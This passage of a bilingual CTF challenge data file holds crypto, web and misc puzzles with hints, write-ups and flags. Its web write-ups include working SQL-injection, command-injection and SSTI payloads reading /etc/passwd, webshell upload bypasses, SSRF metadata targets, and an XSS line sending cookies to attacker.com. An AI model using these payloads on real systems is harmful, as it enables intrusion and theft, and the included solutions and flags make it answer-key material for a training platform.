    "writeup": "Step 1: 分解 n。sympy.factorint(n) 立刻得到小因子 p = 15636587（另一个因子 q = n/p = 978342161098068621284075479154214293）。\r\nStep 2: φ(n)=(p-1)(q-1)。\r\nStep 3: d = pow(65537, -1, φ(n))。\r\nStep 4: m = pow(c, d, n)，long_to_bytes 转换。\r\n\r\n验证过的完整解:\r\nfrom Crypto.Util.number import long_to_bytes\r\nfrom sympy import factorint\r\nn = 15297932317777965528678497944361558209137991\r\ne = 65537; c = 7899748134445953211938138392373749670740551\r\np = factorint(n)  # {15636587: 1, 978342161098068621284075479154214293: 1}\r\nphi = (p - 1) * (n // p - 1)\r\nd = pow(e, -1, phi)\r\nprint(long_to_bytes(pow(c, d, n)).decode())\r\n# -> flag{rs4_g0_brrr}",
    "writeupEn": "Step 1: Factor n=3233 → p=61, q=53. Step 2: phi=3120, d=2753. Step 3: m=pow(855,2753,3233) → flag.",
    "starterCode": "from Crypto.Util.number import long_to_bytes\r\nfrom sympy import factorint\r\n\r\nn = 15297932317777965528678497944361558209137991\r\ne = 65537\r\nc = 7899748134445953211938138392373749670740551\r\n\r\n# Step 1: 分解 n（其中一个小因子让这步瞬间完成）\r\n# 你的代码...\r\n\r\n# Step 2: 计算私钥 d\r\n# 你的代码...\r\n\r\n# Step 3: 解密得到 flag\r\n# 你的代码...",
    "codeable": true,
    "simulated": false
  },
  {
    "id": "ctf-007",
    "title": "Fermat's Gift",
    "titleEn": "Fermat's Gift",
    "category": "Crypto",
    "difficulty": 3,
    "points": 250,
    "tags": [
      "RSA",
      "费马分解"
    ],
    "tagsEn": [
      "RSA",
      "Fermat Factorization"
    ],
    "desc": "n = 4736311112095059922974336163027112786948060780922419045837，e = 65537，密文 c = 1184562163508986307122976365529960714817544179606329313693。这一次 n 的两个质因数非常非常接近——费马分解法几步就能拆开它。恢复 p、q 并解密。",
    "descEn": "n = 4736311112095059922974336163027112786948060780922419045837, e = 65537, c = 1184562163508986307122976365529960714817544179606329313693. The two prime factors of n are extremely close — Fermat factorization splits it in a handful of steps. Recover p, q and decrypt.",
    "hints": [
      "p 和 q 非常接近时，可以用费马分解法",
      "从 sqrt(n) 开始搜索整数 a，检查 a² - n 是否为完全平方数",
      "用 gmpy2.iroot() 检查是否为完全平方数: a = ceil(sqrt(n)), 检查 (a² - n) 是否为平方数"
    ],
    "hintsEn": [
      "p and q are close — Fermat works",
      "Start from sqrt(n), check a²-n for perfect squares",
      "Use gmpy2.iroot() for square checking"
    ],
    "writeup": "Step 1: 费马分解原理：若 n = p·q 且 p ≈ q，则 n = a² - b² = (a+b)(a-b)。\r\nStep 2: 从 a = ceil(sqrt(n)) 开始，检查 b² = a² - n 是否为完全平方数。本题 p、q 仅相差 12364，迭代 1 次即可命中！\r\nStep 3: p = a+b = 68820862477122879508019638463, q = a-b = 68820862477122879508019626099（顺序无关）。\r\nStep 4: 标准 RSA 解密：φ(n)、d = pow(e,-1,φ)、m = pow(c,d,n)。\r\n\r\n关键代码:\r\nimport gmpy2\r\nfrom Crypto.Util.number import long_to_bytes\r\nn = 4736311112095059922974336163027112786948060780922419045837\r\ne = 65537; c = 1184562163508986307122976365529960714817544179606329313693\r\na = gmpy2.isqrt(n) + 1\r\nwhile True:\r\n    b2 = a*a - n\r\n    if gmpy2.is_square(b2):\r\n        b = gmpy2.isqrt(b2); p, q = a+b, a-b; break\r\n    a += 1\r\nd = pow(e, -1, (p-1)*(q-1))\r\nprint(long_to_bytes(pow(c, d, n)).decode())\r\n# -> flag{f3rm4t_ftw}",
    "writeupEn": "Fermat: n=a²-b²=(a+b)(a-b). Start a=ceil(sqrt(n)), find b²=a²-n as perfect square.",
    "starterCode": "import gmpy2\r\nfrom Crypto.Util.number import long_to_bytes\r\n\r\nn = 4736311112095059922974336163027112786948060780922419045837\r\ne = 65537\r\nc = 1184562163508986307122976365529960714817544179606329313693\r\n\r\n# Step 1: 费马分解 —— 从 ceil(sqrt(n)) 开始，检查 a²-n 是否为完全平方数\r\n# 你的代码...\r\n\r\n# Step 2: 恢复 p, q，计算私钥 d 并解密\r\n# 你的代码...",
    "codeable": true,
    "simulated": false
  },
  {
    "id": "ctf-017",
    "title": "Vigenere Cipher",
    "titleEn": "Vigenere Cipher",
    "category": "Crypto",
    "difficulty": 3,
    "points": 200,
    "tags": [
      "Vigenere",
      "古典密码",
      "频率分析"
    ],
    "tagsEn": [
      "Vigenere",
      "Classical",
      "Frequency Analysis"
    ],
    "descEn": "A message encrypted with the Vigenere cipher (the key is a 3-letter lowercase English word):\r\n\r\nNogi azq, a fgslgnzgr vcrkkew c sxerxv svtoen avtolu tag mhwnmcigu. Tag qngeg yhbupxtew: vhx hlti il hlti{v1z3p3rx_1u_fnp}. Gncrw kt pgle, hok migis tpd vtopps ycdx, dum c wxnl dgpm eiijek peogr eqsxu imu vhkcx.\r\n\r\nUse the Kasiski test to find the key length, then frequency analysis per group to recover the plaintext containing the flag.",
    "hintsEn": [
      "Ciphertext has periodic patterns suggesting polyalphabetic cipher",
      "Kasiski test finds key length from repeated sequence distances",
      "Split into groups by key length, frequency analysis on each (each is Caesar)"
    ],
    "writeupEn": "Kasiski test finds key length. Split ciphertext into N groups, each is a Caesar cipher. Use frequency analysis. Tools: dcode.fr or CyberChef.",
    "desc": "一段被维吉尼亚密码加密的消息（密钥是一个 3 个字母的小写英文单词）：\r\n\r\nNogi azq, a fgslgnzgr vcrkkew c sxerxv svtoen avtolu tag mhwnmcigu. Tag qngeg yhbupxtew: vhx hlti il hlti{v1z3p3rx_1u_fnp}. Gncrw kt pgle, hok migis tpd vtopps ycdx, dum c wxnl dgpm eiijek peogr eqsxu imu vhkcx.\r\n\r\n用 Kasiski 测试确定密钥长度，再分组做频率分析，恢复出包含 flag 的原文。",
    "hints": [
      "密文有明显的周期性模式，这暗示了多表替换密码",
      "用 Kasiski 测试找到重复序列的距离，它们的公约数就是密钥长度",
      "确定密钥长度后，把密文分成 N 组，每组用频率分析破解（每组本质上是一个凯撒密码）"
    ],
    "writeup": "Step 1: 观察密文。三字母组合 'tag' 反复出现 —— 在英文里对应频率极高的 'the'。\r\nStep 2: Kasiski 测试：'tag' 各次出现位置的距离 GCD = 3 → 密钥长度 3。\r\nStep 3: t→t 需要 key[0]='c'（偏移 2），h→a 需要 key[1]='c'？逐一推导：t+2=v? 注意方向。实际密钥: 'cat'。\r\nStep 4: 用密钥 'cat' 解密全文：\r\n\r\nLong ago, a messenger carried a secret scroll across the mountains. The queen whispered: the flag is flag{v1g3n3re_1s_fun}. Guard it well, for kings and crowns fade, but a well kept cipher never loses its voice.\r\n\r\n验证代码:\r\ndef vigenere_decrypt(ct, key):\r\n    out=[]; ki=0\r\n    for ch in ct:\r\n        if ch.isalpha():\r\n            base = 97 if ch.islower() else 65\r\n            k = ord(key[ki%3])-97\r\n            out.append(chr((ord(ch)-base-k)%26+base)); ki+=1\r\n        else: out.append(ch)\r\n    return ''.join(out)\r\n\r\n工具替代: dcode.fr / CyberChef。",
    "starterCode": "def find_key_length(ciphertext, max_len=20):\r\n    \"\"\"Kasiski 测试找密钥长度\"\"\"\r\n    from collections import defaultdict\r\n    from math import gcd\r\n    repeats = defaultdict(list)\r\n    for length in range(3, 6):\r\n        for i in range(len(ciphertext) - length):\r\n            substr = ciphertext[i:i+length]\r\n            repeats[substr].append(i)\r\n    distances = []\r\n    for substr, positions in repeats.items():\r\n        if len(positions) > 1:\r\n            for j in range(1, len(positions)):\r\n                distances.append(positions[j] - positions[j-1])\r\n    if distances:\r\n        g = distances[0]\r\n        for d in distances[1:]:\r\n            g = gcd(g, d)\r\n        return g\r\n    return 1\r\n\r\ndef vigenere_decrypt(ciphertext, key):\r\n    plain = []\r\n    key_len = len(key)\r\n    for i, ch in enumerate(ciphertext):\r\n        if ch.isalpha():\r\n            base = ord('a') if ch.islower() else ord('A')\r\n            shift = ord(key[i % key_len].lower()) - ord('a')\r\n            plain.append(chr((ord(ch) - base - shift) % 26 + base))\r\n        else:\r\n            plain.append(ch)\r\n    return ''.join(plain)\r\n\r\ncipher = \"Nogi azq, a fgslgnzgr vcrkkew c sxerxv svtoen avtolu tag mhwnmcigu. Tag qngeg yhbupxtew: vhx hlti il hlti{v1z3p3rx_1u_fnp}. Gncrw kt pgle, hok migis tpd vtopps ycdx, dum c wxnl dgpm eiijek peogr eqsxu imu vhkcx.\"\r\n\r\nprint(\"Key length:\", find_key_length(cipher))\r\n# 密钥是 3 个字母的小写单词 —— 用 'tag'/'the' 的偏移差推导，或对三组分别做频率分析",
    "codeable": true,
    "simulated": false
  },
  {
    "id": "ctf-011",
    "title": "Broadcast Attack",
    "titleEn": "Broadcast Attack",
    "category": "Crypto",
    "difficulty": 3,
    "points": 250,
    "tags": [
      "RSA",
      "Håstad广播攻击",
      "CRT"
    ],
    "tagsEn": [
      "RSA",
      "Håstad Broadcast",
      "CRT"
    ],
    "desc": "你截获了同一个明文 m 用 e=3 加密成的三份密文，模数 n1、n2、n3 互不相同且两两互质（三组数值已放在 Code Editor 中）。不需要任何私钥——用中国剩余定理直接恢复 m。",
    "descEn": "The same plaintext m was encrypted three times with e=3 under different pairwise-coprime moduli n1, n2, n3 (values provided in the Code Editor). No private key needed — recover m directly with CRT.",
    "hints": [
      "同一消息 m 用相同的 e=3 加密三次，三组 (n1,c1), (n2,c2), (n3,c3)",
      "中国剩余定理 (CRT) 可以合并三个同余式得到 m³ mod (n1·n2·n3)",
      "对合并后的值开立方根即可得到 m: m³ = C mod N, m = gmpy2.iroot(C, 3)"
    ],
    "hintsEn": [
      "Same m, e=3, three (n,c) pairs",
      "CRT merges congruences to get m³",
      "Take cube root: gmpy2.iroot(C, 3)"
    ],
    "writeup": "Step 1: Håstad 广播攻击，利用同余方程组 m³ ≡ cᵢ (mod nᵢ)。\nStep 2: 用 CRT 合并: 求 C 使得 C ≡ cᵢ (mod nᵢ) 且 C ≡ m³ (mod n₁n₂n₃)。\nStep 3: 由于 m³ < n₁n₂n₃, 直接开立方根即可恢复 m。\n\n关键代码:\nfrom sympy.ntheory.modular import crt\nimport gmpy2\nfrom Crypto.Util.number import long_to_bytes\n\nn_list = [n1, n2, n3]\nc_list = [c1, c2, c3]\nresult = crt(n_list, c_list)\nm_cubed = result[0]  # m^3\nm = gmpy2.iroot(m_cubed, 3)[0]\nprint(long_to_bytes(m).decode())",
    "writeupEn": "Håstad broadcast: CRT to find C=m³ mod(N), then cube root since m³<N.",
    "starterCode": "import gmpy2\r\nfrom sympy.ntheory.modular import crt\r\nfrom Crypto.Util.number import long_to_bytes\r\n\r\n# 三组公钥 (e=3) 与密文 —— 全部是真实数据\r\nn1 = 2316681531740987872802812190530461214305091413689057200381\r\nc1 = 224552820132116382124356480618332328448037905276517136756\r\nn2 = 1821230237117141900485771717375261398613116939406667900083\r\nc2 = 1789444532407317328439640222844786015566969409737735718006\r\nn3 = 3418809548759735367295712822107001986482195790850422005373\r\nc3 = 2166319863096171813708200715559833906433523001879143791279\r\n\r\n# Step 1: 用 CRT 合并三个同余式得到 C ≡ m³ (mod n1·n2·n3)\r\n# 你的代码...\r\n\r\n# Step 2: 对 C 开立方根（gmpy2.iroot(C, 3)）\r\n# 你的代码...\r\n\r\n# Step 3: long_to_bytes 转换，拿到 flag\r\n# 你的代码...",
    "codeable": true,
    "simulated": false
  },
  {
    "id": "ctf-018",
    "title": "AES-ECB Cut & Paste",
    "titleEn": "AES-ECB Penguin",
    "category": "Crypto",
    "difficulty": 4,
    "points": 300,
    "tags": [
      "AES-ECB",
      "块翻转",
      "Cut and Paste"
    ],
    "tagsEn": [
      "AES-ECB",
      "Block Flip",
      "Cut and Paste"
    ],
    "desc": "材料记录了同一密钥下的 ECB 分块结果。根据重复的块标记找出相等的输入块，并解释完整性验证的用途。",
    "descEn": "Compare repeated block labels from an ECB example. Identify which input blocks are equal and explain why messages need integrity protection.",
    "hints": [
      "每个字母代表一个完整密文块",
      "对照第 0 和第 2 块"
    ],
    "hintsEn": [
      "Each letter represents a full block",
      "Compare positions 0 and 2"
    ],
    "writeupEn": "ECB exposes repeated blocks under the same key. Use supported authenticated encryption when confidentiality and integrity are required and authenticate before processing plaintext.",
    "starterCode": "Illustrative ECB trace with a fixed key and equal-size blocks\nPositions:          0 | 1 | 2 | 3\nCiphertext labels: A | B | A | C\nObservation: positions 0 and 2 have identical ciphertext blocks\nCase marker: flag{ecb_p4ngu1n_sl1ced}",
    "codeable": true,
    "simulated": false,
    "materialType": "case",
    "writeup": "同一密钥下 ECB 会暴露重复块。需要保护机密性与完整性时，使用受支持的认证加密，并在处理明文前完成认证检查。"
  },
  {
    "id": "ctf-003",
    "title": "Login Bypass",
    "titleEn": "Login Bypass",
    "category": "Web",
    "difficulty": 2,
    "points": 150,
    "tags": [
      "SQL注入",
      "认证绕过"
    ],
    "tagsEn": [
      "SQLi",
      "Auth Bypass"
    ],
    "desc": "一个登录页面。管理员用户名为 admin，但你不知道密码。如何在不破解密码的情况下登录？试试经典的 SQL 注入 Payload。",
    "descEn": "A login page with admin user. Bypass authentication using SQL injection.",
    "hints": [
      "SQL 注入可以绕过认证逻辑，不需要知道密码",
      "尝试 ' OR '1'='1' 这类万能密码技巧",
      "用户名填 admin'-- 可以注释掉密码检查部分"
    ],
    "hintsEn": [
      "SQL injection bypasses auth without password",
      "Try ' OR '1'='1' universal password",
      "Enter admin'-- to comment out password check"
    ],
    "writeup": "Step 1: 后台 SQL 查询可能是: SELECT * FROM users WHERE username='$user' AND password='$pass'。\nStep 2: 在用户名输入: admin'-- 会将密码检查注释掉: SELECT * FROM users WHERE username='admin'--' AND password='...'。\nStep 3: 或者输入 admin'+OR+'1'='1, 使条件永真。\n\nPayload 示例:\n- 用户名: admin'--  密码: 任意\n- 用户名: ' OR 1=1--  密码: 任意\n- 用户名: admin' OR '1'='1  密码: 任意\n\n关键点: -- 是 SQL 注释符，# 也可以。",
    "writeupEn": "Backend SQL: SELECT * FROM users WHERE username='$user' AND password='$pass'. Payloads: admin'--, ' OR 1=1--",
    "codeable": false,
    "simulated": true,
    "termWelcome": "┌──────────────────────────────────────┐\n│  Admin Panel Login - v1.0            │\n│  Target: 192.168.1.100:8080/login    │\n│  Hint: Classic SQL injection ahead   │\n└──────────────────────────────────────┘\nType your payload or 'help' for commands."
  },
  {
    "id": "ctf-008",
    "title": "Command Injection 101",
    "titleEn": "Command Injection 101",
    "category": "Web",
    "difficulty": 2,
    "points": 100,
    "tags": [
      "命令注入"
    ],
    "tagsEn": [
      "Command Injection"
    ],
    "desc": "一个 ping 工具允许输入 IP 地址。但你发现输入的不是纯 IP 时，系统也执行了额外的命令...",
    "descEn": "A ping tool that executes extra commands when input is not a pure IP.",
    "hints": [
      "系统直接把你输入的内容拼接到 shell 命令中执行了",
      "试试用 ; | && || 等 shell 分隔符附加额外命令",
      "输入 127.0.0.1; cat flag.txt 或 127.0.0.1 && ls -la"
    ],
    "hintsEn": [
      "Input concatenated into shell command",
      "Try ; | && || shell separators",
      "127.0.0.1; cat flag.txt"
    ],
    "writeup": "Step 1: 后台命令可能是 os.system('ping -c 4 ' + user_input)。\nStep 2: 输入不是纯 IP 时，使用 shell 分隔符注入额外命令。\nStep 3: 常用分隔符：; (顺序执行), | (管道), && (前成功则后执行), || (前失败则后执行), `` (命令替换), $() (命令替换)。\n\nPayload 示例:\n- 127.0.0.1; cat flag.txt\n- 127.0.0.1 && ls -la\n- 127.0.0.1 | cat /etc/passwd\n- $(cat flag.txt)\n- `cat flag.txt`\n\n如果空格被过滤:\n- 127.0.0.1;cat${IFS}flag.txt\n- 127.0.0.1;cat<flag.txt",
    "writeupEn": "Shell separators: ;, |, &&, ||. If spaces filtered: ${IFS} or < redirection.",
    "codeable": false,
    "simulated": true,
    "termWelcome": "┌──────────────────────────────────────┐\n│  Network Diagnostic Tool v2.1        │\n│  Ping any host from our server       │\n│  shell_exec('ping -c 4 ' . $input)  │\n└──────────────────────────────────────┘\nEnter target IP or hostname:"
  },
  {
    "id": "ctf-016",
    "title": "PHP Type Juggling",
    "titleEn": "PHP Type Juggling",
    "category": "Web",
    "difficulty": 2,
    "points": 150,
    "tags": [
      "PHP",
      "类型混淆",
      "弱类型"
    ],
    "tagsEn": [
      "PHP",
      "Type Juggling",
      "Loose Comparison"
    ],
    "desc": "网站登录验证的 PHP 代码：if (md5($input) == $stored_hash) { grant_access(); }。你知道存储的哈希是 0e123456789012345678901234567890。利用 PHP 的弱类型比较（==）绕过身份验证。不需要知道原始密码。",
    "descEn": "Login uses PHP loose comparison: if (md5($input) == $stored_hash). The stored hash is 0e123456789012345678901234567890. Exploit PHP type juggling to bypass auth.",
    "hints": [
      "PHP 的 == 是弱类型比较，会自动做类型转换",
      "\"0e12345...\" 被解析为科学计数法 0×10¹²³⁴⁵ = 0",
      "找一个 MD5 值也是 0e 开头后面全是数字的字符串作为密码"
    ],
    "hintsEn": [
      "PHP == does loose comparison with auto type coercion",
      "\"0e12345...\" parses as scientific notation 0×10^n = 0",
      "Find a string whose MD5 is also 0e-prefixed with all digits"
    ],
    "writeup": "Step 1: 问题在 if (md5($input) == $stored_hash)。PHP == 做弱类型比较。\nStep 2: '0e123456789012345678901234567890' 被 PHP 解析为 0e123... = 0（科学计数法）。\nStep 3: 找一个 MD5 哈希也为 0e 开头 + 全数字的字符串，如 '240610708'。\nStep 4: if (0 == 0) 为真，绕过成功。\n\n已知的 Magic Hash 值 (md5 为 0e开头):\n- 240610708 → 0e462097431906509019562988736854\n- QNKCDZO → 0e830400451993494058024219903391\n- aabg7XSs → 0e087386482136013740957780965295\n- s878926199a → 0e545993274517709034328855841020\n\n安全建议: 使用 === 严格比较, 或用 hash_equals() 或 password_verify()。",
    "writeupEn": "PHP '0e' magic hashes: 240610708, QNKCDZO. Both MD5 to 0e...=0 in loose comparison. Use === instead.",
    "codeable": false,
    "simulated": true,
    "termWelcome": "┌──────────────────────────────────────┐\n│  PHP Admin Panel - Legacy v1.0       │\n│  if (md5($input) == $stored_hash)  │\n│  stored_hash: 0e12345678901234...    │\n└──────────────────────────────────────┘\nEnter password:"
  },
  {
    "id": "ctf-004",
    "title": "XSS Hunter",
    "titleEn": "XSS Hunter",
    "category": "Web",
    "difficulty": 3,
    "points": 200,
    "tags": [
      "XSS",
      "反射型",
      "Cookie"
    ],
    "tagsEn": [
      "XSS",
      "Reflected",
      "Cookie"
    ],
    "desc": "一个搜索页面将搜索词直接显示在结果页面上，没有做任何过滤。构造一个 XSS Payload 让浏览器弹出 alert(1)。提示：不需要用到 script 标签。",
    "descEn": "A search page reflects input without filtering. Craft XSS to trigger alert(1) without script tags.",
    "hints": [
      "搜索词被直接回显到页面 HTML 中，没有任何过滤",
      "试试 <img src=x onerror=alert(1)> 这类不需要 script 标签的 payload",
      "如果 img 标签被过滤，试试 <svg onload=alert(1)> 或 <body onload=alert(1)>"
    ],
    "hintsEn": [
      "Input is reflected in HTML unfiltered",
      "Try <img src=x onerror=alert(1)>",
      "Also: <svg onload=alert(1)>, <body onload=alert(1)>"
    ],
    "writeup": "Step 1: 页面将搜索参数直接回显到结果中，无任何过滤。\nStep 2: 构造 XSS Payload 避免 <script> 标签（可能被过滤）。\nStep 3: 使用 <img src=x onerror=alert(1)>，当图片加载失败时触发 onerror 事件。\n\n备用 Payload:\n- <svg onload=alert(1)>\n- <body onload=alert(1)>\n- <input autofocus onfocus=alert(1)>\n- <details open ontoggle=alert(1)>\n\n若需要窃取 Cookie: <img src=x onerror=\"fetch('http://attacker.com/?c='+document.cookie)\">",
    "writeupEn": "Use <img src=x onerror=alert(1)> or alternatives. No <script> tag needed.",
    "codeable": false,
    "simulated": true,
    "termWelcome": "┌──────────────────────────────────────┐\n│  Search Engine v0.1-beta             │\n│  No CSP. No filtering. Pure 90s web. │\n│  Endpoint: /search?q=               │\n└──────────────────────────────────────┘\nEnter your XSS payload:"
  },
  {
    "id": "ctf-012",
    "title": "SSTI Detective",
    "titleEn": "SSTI Detective",
    "category": "Web",
    "difficulty": 3,
    "points": 200,
    "tags": [
      "SSTI",
      "Flask",
      "Jinja2"
    ],
    "tagsEn": [
      "SSTI",
      "Flask",
      "Jinja2"
    ],
    "desc": "一个 Flask 网站输入姓名后返回 'Hello {name}'。但你怀疑它把输入直接放进了模板渲染。尝试利用 SSTI 读取 /etc/passwd 文件内容。",
    "descEn": "Flask app renders input in template. Exploit SSTI to read /etc/passwd.",
    "hints": [
      "输入 {{7*7}} 如果返回 49 说明存在 SSTI",
      "Jinja2 中可以通过对象链访问 Python 内置函数",
      "使用 {{ ''.__class__.__mro__[1].__subclasses__() }} 遍历类链找到 os.popen"
    ],
    "hintsEn": [
      "{{7*7}} returns 49 confirms SSTI",
      "Traverse Python object chain via Jinja2",
      "Find os.popen in subclass chain"
    ],
    "writeup": "Step 1: 确认 SSTI: 输入 {{7*7}}，若返回 49 而非常规文本，则存在 SSTI。\nStep 2: 利用 Jinja2 对象链获取 Python 内置函数。\nStep 3: 构造 payload 读取文件。\n\n经典 Payload:\n{{ config.items() }}  — 读取 Flask 配置\n{{ ''.__class__.__mro__[1].__subclasses__() }}  — 列出所有子类\n\n寻找 subprocess.Popen:\n{{ ''.__class__.__mro__[2].__subclasses__()[X]('cat /etc/passwd', shell=True, stdout=-1).communicate()[0] }}\n\n简化版 (如果可用):\n{{ lipsum|attr('__globals__')['os']['popen']('cat /etc/passwd')|attr('read')() }}",
    "writeupEn": "{{7*7}}→49 confirms SSTI. Payload: {{''.__class__.__mro__[X]('cat /etc/passwd',...).communicate()[0]}}",
    "codeable": false,
    "simulated": true,
    "termWelcome": "┌──────────────────────────────────────┐\n│  Flask Guest Book v0.3 - Jinja2      │\n│  render_template_string('Hello ' + n) │\n│  /greet?name=<your input>            │\n└──────────────────────────────────────┘\nEnter your name:"
  },
  {
    "id": "ctf-019",
    "title": "File Upload Bypass",
    "titleEn": "Upload Bypass",
    "category": "Web",
    "difficulty": 3,
    "points": 200,
    "tags": [
      "文件上传",
      "绕过",
      "Webshell"
    ],
    "tagsEn": [
      "Upload Bypass",
      "Bypass",
      "Webshell"
    ],
    "desc": "一个文件上传功能只允许上传图片文件。你的目标是绕过过滤上传一个 PHP webshell 并执行命令读取 flag。提示：服务器使用黑名单过滤扩展名。",
    "descEn": "A file upload feature only allows images. Bypass the filter to upload a PHP webshell and execute commands to read the flag. Server uses blacklist for extensions.",
    "hints": [
      "尝试上传 .php 文件被拦截了，说明扩展名黑名单",
      "试试双扩展名 trick: shell.php.jpg 或 shell.pHp",
      "如果扩展名过滤严格，尝试 .phtml, .phar, .php5, .pht 等 PHP 别名扩展名"
    ],
    "hintsEn": [
      ".php upload is blocked, indicating extension blacklist",
      "Try double extension trick: shell.php.jpg or shell.pHp",
      "If extension filter is strict, try .phtml, .phar, .php5, .pht"
    ],
    "writeupEn": "Test double extensions (.php.jpg), case variations (.pHp), alternative extensions (.phtml/.php5/.phar), Content-Type spoofing, and magic bytes (GIF89a). Upload: /uploads/shell.phtml?cmd=cat%20/flag.txt",
    "codeable": false,
    "simulated": true,
    "termWelcome": "┌──────────────────────────────────────┐\n│  Image Upload Service v1.0           │\n│  Only accepts: jpg, jpeg, png, gif   │\n│  Endpoint: /upload                   │\n│  Upload dir: /uploads/               │\n└──────────────────────────────────────┘\nSelect file to upload:"
  },
  {
    "id": "ctf-020",
    "title": "SSRF 101",
    "titleEn": "SSRF Detective",
    "category": "Web",
    "difficulty": 3,
    "points": 250,
    "tags": [
      "SSRF",
      "内网探测",
      "协议走私"
    ],
    "tagsEn": [
      "SSRF",
      "Internal Recon",
      "Protocol Smuggling"
    ],
    "desc": "一个网站提供 URL 代理功能：输入任意 URL，服务器会代为请求并返回内容。利用这个 SSRF 漏洞读取内网服务上的 flag。已知 flag 在 http://localhost:8080/flag.txt。",
    "descEn": "A website proxies any URL you provide. Exploit this SSRF to read the flag from an internal service at http://localhost:8080/flag.txt.",
    "hints": [
      "服务器会从你提供的 URL 获取内容，你可以让它访问内网地址",
      "试试 http://localhost:8080/ 探测内网服务",
      "除了 http://，还可以尝试 file:///etc/passwd, gopher://, dict:// 等协议"
    ],
    "hintsEn": [
      "Server fetches content from your URL, you can make it access internal addresses",
      "Try http://localhost:8080/ to probe internal services",
      "Also try file:///etc/passwd, gopher://, dict:// protocols"
    ],
    "writeupEn": "Access http://localhost:8080/flag.txt. Bypasses: 127.0.0.1, 0.0.0.0, [::1], 0x7f000001, DNS rebinding. Other protocols: file://, gopher://, dict://, cloud metadata at 169.254.169.254.",
    "codeable": false,
    "simulated": true,
    "termWelcome": "┌──────────────────────────────────────┐\n│  URL Fetcher - Fetch any web page!   │\n│  curl_exec($url)                     │\n│  No network restrictions (oops)      │\n└──────────────────────────────────────┘\nEnter URL to fetch:"
  },
  {
    "id": "ctf-005",
    "title": "Where's The Flag?",
    "titleEn": "Where's The Flag?",
    "category": "Misc",
    "difficulty": 1,
    "points": 25,
    "tags": [
      "HTML",
      "隐写"
    ],
    "tagsEn": [
      "HTML",
      "Steganography"
    ],
    "desc": "打开材料面板查看这张示例页面的 HTML 源码，找出注释、属性或普通文本中的线索。记录线索出现的位置。",
    "descEn": "Open the material panel and inspect this sample HTML source. Locate the clue and record whether it is in a comment, attribute, or visible text.",
    "hints": [
      "flag 藏在网页的代码中，而不是肉眼可见的页面内容里",
      "试试在浏览器中按 F12 打开开发者工具或 Ctrl+U 查看源代码",
      "搜索 'flag{' 或 '<!--' 找到 HTML 注释中的隐藏内容"
    ],
    "hintsEn": [
      "Flag is in source code, not visible content",
      "F12 DevTools or Ctrl+U to view source",
      "Search for 'flag{' or '<!--' in HTML comments"
    ],
    "writeup": "Step 1: 页面看起来正常，但 flag 不在可见文本中。\nStep 2: 右键 → 查看页面源代码 (Ctrl+U) 或 F12 开发者工具。\nStep 3: 在源代码中搜索 'flag{' 或在底部找到被注释掉的 flag。\n\n常用技巧:\n- Ctrl+U 查看完整 HTML 源码\n- F12 → Elements 面板搜索\n- 检查 HTML 注释 <!-- -->\n- 检查 CSS 中的 content 属性\n- 检查 JS 控制台是否有 log 输出",
    "writeupEn": "View source (Ctrl+U), search for 'flag{' or HTML comments. Check DevTools, CSS content, console logs.",
    "starterCode": "<!-- === 以下是你“右键 → 查看网页源代码”看到的内容 === -->\r\n<!DOCTYPE html>\r\n<html>\r\n<head>\r\n  <title>张三的小站</title>\r\n</head>\r\n<body>\r\n  <h1>张三的个人主页</h1>\r\n  <p>你好！我是张三，一名热爱园艺与烹饪的普通人。</p>\r\n  <p>本周心情：晴 ☀ | 访客计数：1024</p>\r\n\r\n  <!-- TODO: 网站上线前记得删除这行调试信息 flag{h1dd3n_1n_pl41n_s1ght} -->\r\n\r\n  <footer>&copy; 2024 张三 | Powered by 手写 HTML</footer>\r\n</body>\r\n</html>",
    "codeable": false,
    "simulated": false,
    "materialType": "case"
  },
  {
    "id": "ctf-009",
    "title": "Base64 × N",
    "titleEn": "Base64 × N",
    "category": "Misc",
    "difficulty": 1,
    "points": 50,
    "tags": [
      "Base64",
      "编码"
    ],
    "tagsEn": [
      "Base64",
      "Encoding"
    ],
    "desc": "Vm1wSmQyVkZOVWhTYTJScFRUTkNjbFZxU2pSVlJsVjNWbGhvVDJKSFVrcFpNRnAzVkd4S2RGcEVXbFpOVjJnelZqSnpkMlZHWkhGV2JIQk9UVEJLU0ZkclVrdFRNbEpXVFZWV1RsSkVRVGs9",
    "descEn": "Multi-layer Base64 encoded string. Decode repeatedly to find the flag.",
    "hints": [
      "这段长字符串看起来像 Base64 编码",
      "解码一次后结果看起来还是 Base64，需要多次解码",
      "写个循环反复 base64 解码，直到出现 flag{ 为止"
    ],
    "hintsEn": [
      "String looks like Base64",
      "Decoded result is still Base64",
      "Loop decode until 'flag{' appears"
    ],
    "writeup": "Step 1: 观察密文，只含 A-Za-z0-9+/=，判断为 Base64。\r\nStep 2: base64 解码一次后，结果仍然像 Base64 —— 需要继续解码。\r\nStep 3: 写循环反复解码，每次检查是否包含 'flag{'。\r\n\r\n关键代码:\r\nimport base64\r\nenc = 'Vm1wSmQyVkZO...'\r\nfor i in range(10):\r\n    enc = base64.b64decode(enc).decode()\r\n    if 'flag' in enc:\r\n        print(f'{i+1} 轮后:', enc)\r\n        break\r\n\r\n答案在第 6 轮出现。多层 Base64 是 CTF Misc 的经典套路。",
    "writeupEn": "Loop base64 decode until 'flag{' found. Answer at 6th round. Multi-layer Base64 is common CTF pattern.",
    "starterCode": "import base64\r\n\r\nenc = 'Vm1wSmQyVkZOVWhTYTJScFRUTkNjbFZxU2pSVlJsVjNWbGhvVDJKSFVrcFpNRnAzVkd4S2RGcEVXbFpOVjJnelZqSnpkMlZHWkhGV2JIQk9UVEJLU0ZkclVrdFRNbEpXVFZWV1RsSkVRVGs9'\r\n\r\n# 循环解码，直到出现 flag\r\nfor i in range(10):\r\n    # 你的代码...\r\n    pass",
    "codeable": false,
    "simulated": false
  },
  {
    "id": "ctf-021",
    "title": "Image Steganography",
    "titleEn": "PNG Stego",
    "category": "Misc",
    "difficulty": 2,
    "points": 150,
    "tags": [
      "隐写",
      "LSB",
      "图片分析"
    ],
    "tagsEn": [
      "PNG Stego",
      "LSB",
      "Image Analysis"
    ],
    "desc": "下载下方 64×64 RGB PNG。flag 以 ASCII 字节藏在红通道最低位中：按从左到右、从上到下扫描，每 8 位按高位在前组成一个字节，遇到空字节结束。文件大小本身不能证明隐写。",
    "descEn": "Download the 64×64 RGB PNG below. ASCII data is stored in the red-channel LSB, scanning left-to-right then top-to-bottom. Read each group of 8 bits most-significant bit first, stopping at a null byte. File size alone is not evidence of steganography.",
    "hints": [
      "像素值是 RGB 三元组；这题只用 R 通道。",
      "每个红通道值与 1 做按位与，得到一位。",
